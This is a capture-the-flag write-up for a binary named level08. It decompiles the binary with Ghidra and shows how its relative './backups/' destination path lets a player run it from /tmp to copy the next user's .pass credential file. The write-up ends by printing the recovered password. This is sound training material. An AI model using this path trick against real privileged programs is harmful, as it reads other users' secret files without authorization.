# Program behavior

We can see that program reports to fail at opening the first argument.

``` bash
./level08 input
ERROR: Failed to open input
```

# Static analysis 

## Ghidra

``` c
undefined8 main(int param_1,undefined8 *param_2)

{
   char cVar1;
   int __fd;
   int iVar2;
   FILE *pFVar3;
   FILE *__stream;
   ulong uVar4;
   char *pcVar5;
   long in_FS_OFFSET;
   byte bVar6;
   char local_79;
   char local_78 [104];
   long local_10;
   
   bVar6 = 0;
   local_10 = *(long *)(in_FS_OFFSET + 0x28);
   local_79 = -1;
   if (param_1 != 2) {
      printf("Usage: %s filename\n",(char *)*param_2);
   }
   pFVar3 = fopen("./backups/.log","w");
   if (pFVar3 == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n","./backups/.log");
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   log_wrapper(pFVar3,"Starting back up: ",param_2[1]);
   __stream = fopen((char *)param_2[1],"r");
   if (__stream == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   builtin_strncpy(local_78,"./backups/",0xb);
   uVar4 = 0xffffffffffffffff;
   pcVar5 = local_78;
   do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + (ulong)bVar6 * -2 + 1;
   } while (cVar1 != '\0');
   strncat(local_78,(char *)param_2[1],99 - (~uVar4 - 1));
   __fd = open(local_78,0xc1,0x1b0);
   if (__fd < 0) {
      printf("ERROR: Failed to open %s%s\n","./backups/",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
   while( true ) {
      iVar2 = fgetc(__stream);
      local_79 = (char)iVar2;
      if (local_79 == -1) break;
      write(__fd,&local_79,1);
   }
   log_wrapper(pFVar3,"Finished back up ",param_2[1]);
   fclose(__stream);
   close(__fd);
   if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                               /* WARNING: Subroutine does not return */
      __stack_chk_fail();
   }
   return 0;
}
```

## Code Analysis

Let's take a look at the main functonality of this program

``` c
 while( true ) {
      iVar2 = fgetc(__stream);
      local_79 = (char)iVar2;
      if (local_79 == -1) break;
      write(__fd,&local_79,1);
   }
```

Copies file from __stream to __fd char by char.
 
So lets take a look what are conditions for source(__stream) and destionation(__fd).

``` c
__stream = fopen((char *)param_2[1],"r");
   if (__stream == (FILE *)0x0) {
      printf("ERROR: Failed to open %s\n",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
```

Source is a file on the path given in the first argument.

 
``` c
builtin_strncpy(local_78,"./backups/",0xb);
   uVar4 = 0xffffffffffffffff;
   pcVar5 = local_78;
   do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar1 = *pcVar5;
      pcVar5 = pcVar5 + (ulong)bVar6 * -2 + 1;
   } while (cVar1 != '\0');
   strncat(local_78,(char *)param_2[1],99 - (~uVar4 - 1));
   __fd = open(local_78,0xc1,0x1b0);
   if (__fd < 0) {
      printf("ERROR: Failed to open %s%s\n","./backups/",(char *)param_2[1]);
                               /* WARNING: Subroutine does not return */
      exit(1);
   }
```

Destination is file on path `./backups/$ARG1`, 

We can also see that programs logs progression into `./backups/.log`.

# Design payload

In this case we do not need to exploit but use program to copy .pass somewhere we can read it.

Best location for this is `/tmp`.

``` bash
cd /tmp
```

Since `open` does not create needed directies we need to prepare them. Since we know `.pass` is on path `/home/users/level09` 
We create:

``` bash
mkdir backups
mkdir backups/home
mkdir backups/home/users
mkdir backups/home/users/level09
```

After that we only need to call program in level08 to copy .pass from level09 to backups in /tmp.

``` bash
/home/users/level08/level08 /home/users/level09/.pass
```

and cat the file:

``` bash
cat backups/home/users/level09/.pass˛
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```

# Pass

```
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```